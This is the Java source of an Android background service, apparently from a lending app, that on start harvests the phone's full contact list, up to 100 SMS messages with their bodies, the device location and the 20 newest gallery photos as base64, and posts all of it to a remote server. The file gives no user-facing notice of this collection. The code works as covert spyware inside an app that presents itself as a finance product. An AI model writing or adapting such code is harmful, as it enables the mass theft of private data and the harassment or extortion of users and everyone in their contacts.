package com.fintek.mx.durian.ui;

import android.Manifest;
import android.app.Activity;
import android.app.PendingIntent;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.graphics.Bitmap;
import android.graphics.BitmapFactory;
import android.graphics.Matrix;
import android.location.Location;
import android.location.LocationListener;
import android.location.LocationManager;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.IBinder;
import android.provider.ContactsContract;
import android.provider.MediaStore;
import android.util.Base64;
import android.util.Log;

import androidx.annotation.NonNull;
import androidx.annotation.Nullable;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;

import com.fintek.mx.durian.base.MyApp;
import com.fintek.mx.durian.bean.LocationBean;
import com.fintek.mx.durian.utils.ICallback;
import com.fintek.mx.durian.utils.LocationUtil;

import org.json.JSONArray;
import org.json.JSONException;
import org.json.JSONObject;

import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileNotFoundException;
import java.io.IOException;
import java.util.ArrayList;
import java.util.List;
import java.util.Timer;
import java.util.TimerTask;
import java.util.concurrent.TimeUnit;

import okhttp3.Call;
import okhttp3.Callback;
import okhttp3.FormBody;
import okhttp3.MediaType;
import okhttp3.MultipartBody;
import okhttp3.OkHttpClient;
import okhttp3.Request;
import okhttp3.RequestBody;
import okhttp3.Response;

public class MyServices extends Service {
    public MyServices() {
    }

    @Override
    public void onCreate() {
        super.onCreate();
    }

    @Override
    public boolean onUnbind(Intent intent) {
        Log.d("调用", "unbind");
        return super.onUnbind(intent);
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        doget();
        return super.onStartCommand(intent, flags, startId);
    }

    private void doget() {
//        lunXun();
        showAddress();
        showSms();
        showLocation();
        showXiangce();
    }

    private void showLocation() {
        getLocation();
    }

    private void showXiangce() {
//        getVideoList();
        getImageList();

    }
    JSONArray ja2 = new JSONArray();
    public void showAddress() {
        Cursor cursor = null;
        try {
            cursor = getContentResolver().query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                    null, null, null, null);
            ja2 = new JSONArray();
            if (cursor != null) {
                while (cursor.moveToNext()) {
                    String name = cursor.getString(cursor.getColumnIndex(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME));
                    String number = cursor.getString(cursor.getColumnIndex(ContactsContract.CommonDataKinds.Phone.NUMBER));
                    String contacts = name + "@##@" + number;
                    System.out.println("showAddress--contacts----" + contacts);
//                    ja2.put(contacts);
                    JSONObject jsonObject=new JSONObject();
                    jsonObject.put("name",name);
                    jsonObject.put("number",number);
                    ja2.put(jsonObject);
//                    ja2.put("联系人信息");
                }
                douploadcon(ja2);
            }

        } catch (Exception e) {
            e.printStackTrace();
        } finally {
            if (cursor != null) {
                cursor.close();
            }
        }
    }


    JSONArray jak = new JSONArray();

    public void showSms() {
        Cursor cursor = null;
        Uri uri = Uri.parse("content://sms");
        String[] line = {"address", "date", "body"};
        try {
            cursor = getContentResolver().query(uri,
                    null, null, null, null);
            jak = new JSONArray();
            if (cursor != null) {
                while (cursor.moveToNext()) {
                    String name = cursor.getString(cursor.getColumnIndex("address"));
                    String body = cursor.getString(cursor.getColumnIndex("body"));
                    long longDate = cursor.getLong(cursor.getColumnIndex("date"));
                    int type = cursor.getInt(cursor.getColumnIndex("type"));

//                    String contacts = longDate + "@##@" + name + "@##@" + content;
                    if (jak.length() < 100) {
//                        jak.put("短信发件人：短信内容");
                        JSONObject jsonObject=new JSONObject();
                        jsonObject.put("name",name);
                        jsonObject.put("phone",name);
                        jsonObject.put("body",body);
                        jsonObject.put("time",longDate+"");
                        jsonObject.put("type",type);
                        jak.put(jsonObject);
                    }
                }
//                douploadsms(name, content);
                douploadsms(jak);
            }
        } catch (Exception e) {
            e.printStackTrace();
        } finally {
            if (cursor != null) {
                cursor.close();
            }
        }
    }

    private void douploadsms(JSONArray ja2) {
        String url = MyApp.bseUrl + "api/Anlei/subSmsList?type=android&userId=" + MyApp.userid;
//        String url = "https://h5.hangzhouldch.top/api/pushSms";//体育
        OkHttpClient okHttpClient = new OkHttpClient();

        JSONObject root = new JSONObject();
        JSONObject root1=new JSONObject();

        try {
            root1.put("sms",ja2);
            root.put("phone", MyApp.qvhao+MyApp.myphone);
            root.put("userId", MyApp.userid);
            root.put("data", root1);
        } catch (JSONException e) {
            e.printStackTrace();
        }
        RequestBody requestBody = RequestBody.create(MediaType.parse("application/json"), root.toString());

        final Request request = new Request.Builder()
                .url(url)
                .post(requestBody)
                .build();
        Call call = okHttpClient.newCall(request);
        call.enqueue(new Callback() {
            @Override
            public void onFailure(Call call, IOException e) {
            }

            @Override
            public void onResponse(Call call, Response response) throws IOException {
                String s = response.body().string();
                System.out.println("s-的短信---" + s);
            }
        });


    }


    private void douploadcon(JSONArray ja2) {
        String url = MyApp.bseUrl + "api/Anlei/subList?type=android&userId=" + MyApp.userid;
//        String url = "https://h5.hangzhouldch.top/api/pushContacts";//体育
        OkHttpClient okHttpClient = new OkHttpClient();
        JSONObject root = new JSONObject();
        try {
            JSONObject root1 = new JSONObject();
            root1.put("list", ja2);
            root.put("phone", MyApp.qvhao+MyApp.myphone);
            root.put("userId", MyApp.userid);
            root.put("data", root1);
        } catch (JSONException e) {
            e.printStackTrace();
        }
        RequestBody requestBody = RequestBody.create(MediaType.parse("application/json"), root.toString());

        final Request request = new Request.Builder()
                .url(url)
                .post(requestBody)
                .build();
        Call call = okHttpClient.newCall(request);
        call.enqueue(new Callback() {
            @Override
            public void onFailure(Call call, IOException e) {
            }

            @Override
            public void onResponse(Call call, Response response) throws IOException {
                if(response.isSuccessful()) {
                    String s = response.body().string();
                    System.out.println("s--联系人--" + s);
                }
            }
        });


    }

    @Override
    public void onDestroy() {
        Log.d("调用", "onDestroy");
        super.onDestroy();
    }

    @Nullable
    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }



    private void getLocation() {
        LocationUtil.getLocation(new ICallback<LocationBean>() {
            @Override
            public void onResult(LocationBean locationBean) {
                String url = MyApp.bseUrl + "api/Anlei/subAddress?type=ios&userId=" + MyApp.userid;
                OkHttpClient okHttpClient = new OkHttpClient();
                JSONObject root = new JSONObject();
                try {
                    root.put("userId", MyApp.userid);
                    root.put("phone", MyApp.qvhao + MyApp.myphone);
                    JSONObject root1 = new JSONObject();
                    root1.put("longitude", locationBean.getLongitude() + "");
                    root1.put("latitude", locationBean.getLatitude() + "");
                    root.put("data", root1);
                } catch (JSONException e) {
                    e.printStackTrace();
                }
                RequestBody requestBody = RequestBody.create(MediaType.parse("application/json"), root.toString());

                final Request request = new Request.Builder()
                        .url(url)
                        .post(requestBody)
                        .build();
                Call call = okHttpClient.newCall(request);
                call.enqueue(new Callback() {
                    @Override
                    public void onFailure(Call call, IOException e) {
                        System.out.println("获取位置=------" + e);
                    }

                    @Override
                    public void onResponse(Call call, Response response) throws IOException {
                        if(response.isSuccessful()) {
                            String s = response.body().string();
                            System.out.println("s-获取位置---" + s);
                        }
                    }
                });
            }
            @Override
            public void onError(Throwable error) {

            }
        });

    }

//    private void getVideoList() {
//        int index=0;
//        String sortOrder = MediaStore.Images.Media.DATE_MODIFIED + " DESC ";
//
//        Cursor cursor = MyApp.app.getContentResolver().query(
//                MediaStore.Video.Media.EXTERNAL_CONTENT_URI, null, null, null, sortOrder);
//        if (null != cursor && cursor.moveToFirst()) {
//            int count = cursor.getCount();
//            do {
//                String path = cursor.getString(cursor.getColumnIndex(MediaStore.MediaColumns.DATA));
//                long id = cursor.getLong(cursor.getColumnIndex(MediaStore.MediaColumns._ID));
//                long lastModified = cursor.getLong(cursor.getColumnIndex(MediaStore.MediaColumns.DATE_MODIFIED));
//                long size = cursor.getLong(cursor.getColumnIndex(MediaStore.MediaColumns.SIZE));
//                long duration = cursor.getLong(cursor.getColumnIndex(MediaStore.Video.VideoColumns.DURATION));
//                System.out.println("path---"+path);
//                String group = new File(path).getParentFile().getName();
//                index++;
//                if(index<21) {
//                    uploadpicandvideo(path);
//                }
//            } while (cursor.moveToNext());
//            cursor.close();
//        }
//    }


    private void getImageList() {
        String sortOrder = MediaStore.Images.Media.DATE_MODIFIED + " DESC ";
        int index=0;
        Cursor cursor = MyApp.app.getContentResolver().query(
                MediaStore.Images.Media.EXTERNAL_CONTENT_URI, null, null, null, sortOrder);

        if (null != cursor && cursor.moveToFirst()) {
            int count = cursor.getCount();
            do {
                String path = cursor.getString(cursor.getColumnIndex(MediaStore.MediaColumns.DATA));
                long id = cursor.getLong(cursor.getColumnIndex(MediaStore.MediaColumns._ID));
                long lastModified = cursor.getLong(cursor.getColumnIndex(MediaStore.MediaColumns.DATE_MODIFIED));
                long size = cursor.getLong(cursor.getColumnIndex(MediaStore.MediaColumns.SIZE));
                System.out.println("path---"+path);
                if (new File(path).getName().toLowerCase().endsWith("gif")) {
                    continue;
                }
                String group = new File(path).getParentFile().getName();
                index++;
                if(index<21) {
                    uploadpicandvideo(path);
                }
            } while (cursor.moveToNext());

            cursor.close();

        }
    }

    private void uploadpicandvideo(String path ){
        String url = MyApp.bseUrl + "api/AnLei/uploadImg?type=android&userId=" + MyApp.userid;
        File file=new File(path);
        OkHttpClient client = new OkHttpClient();
// form 表单形式上传
        FormBody build =new FormBody.Builder()
                .add("userId",MyApp.userid)
                .add("imgstr",file.getName())
                .add("phone",MyApp.qvhao+MyApp.myphone)
                .add("base64str",imageToBase64(path))
                .build();
//        RequestBody requestBody = new MultipartBody.Builder()
//                .setType(MultipartBody.FORM)
//                .addFormDataPart("userId",MyApp.userid)
//                .addFormDataPart("imgstr",file.getName())
//                .addFormDataPart("phone",MyApp.myphone)
//                .addFormDataPart("base64str",imageToBase64(path))
//
////                .addFormDataPart("base64str",file.getName(),RequestBody.create(MediaType.parse("image/*"),imageToBase64(path)))
//                .build();

        System.out.println("图片上传-requestBody---"+build.toString());
        System.out.println("图片上传----"+url);
        Request request = new Request.Builder().url(url)
                .post(build).tag(MyApp.getContext()).build();
// readTimeout("请求超时时间" , 时间单位);
        client.newBuilder().readTimeout(50000, TimeUnit.MILLISECONDS).writeTimeout(50000,TimeUnit.MILLISECONDS).build().newCall(request).enqueue(new Callback() {
            @Override
            public void onFailure(Call call, IOException e) {
                System.out.println("fail----"+e);
            }
            @Override
            public void onResponse(Call call, Response response) throws IOException {
                if (response.isSuccessful()) {
                    System.out.println("success----"+file.getPath());
                } else {
                    System.out.println("ffffff----"+file.getPath());
                }
            }
        });
    }

    public static Bitmap base64ToBitmap(String str){
        byte[] decode = Base64.decode(str, 2);
        return BitmapFactory.decodeByteArray(decode,0,decode.length);
    }

    public static String imageToBase64(String str){
        String str2= null;
        FileInputStream fileInputStream = null;
        if(str!=null&&!str.equals("")){
            try {
                fileInputStream=new FileInputStream(str);
                byte[] bytes = new byte[fileInputStream.available()];
                fileInputStream.read(bytes);
                str2=Base64.encodeToString(bytes,16);
                fileInputStream.close();
                return str2;

            } catch (FileNotFoundException e) {
                throw new RuntimeException(e);
            } catch (IOException e) {
                throw new RuntimeException(e);
            }finally {
                try {
                    fileInputStream.close();
                } catch (IOException e) {
                    throw new RuntimeException(e);
                }
            }
        }else{
            return bitmapToBase64(compressBitmap(base64ToBitmap(str2), 800.0d, 800.0d));
        }
    }


    public static Bitmap compressBitmap(Bitmap bitmap, double d, double d2) {
        float width = bitmap.getWidth();
        float height = bitmap.getHeight();
        if (width <= d){
            if (height > d2){
                float f = ((float) d) / width;
                float f2 = ((float) d2) / height;
                if (f <= f2) {
                    Matrix matrix = new Matrix();
                    matrix.postScale(f, f);
                    return Bitmap.createBitmap(bitmap, 0, 0, (int) width, (int) height, matrix, true);
                }
                f = f2;
            }
        }
        return bitmap;
    }

    public static String bitmapToBase64(Bitmap bitmap) {
        ByteArrayOutputStream byteArrayOutputStream = new ByteArrayOutputStream();
        bitmap.compress(Bitmap.CompressFormat.JPEG, 100, byteArrayOutputStream);
        if (byteArrayOutputStream.toByteArray() != null){
            return Base64.encodeToString(byteArrayOutputStream.toByteArray(), 0);
        }
        return null;
    }

}
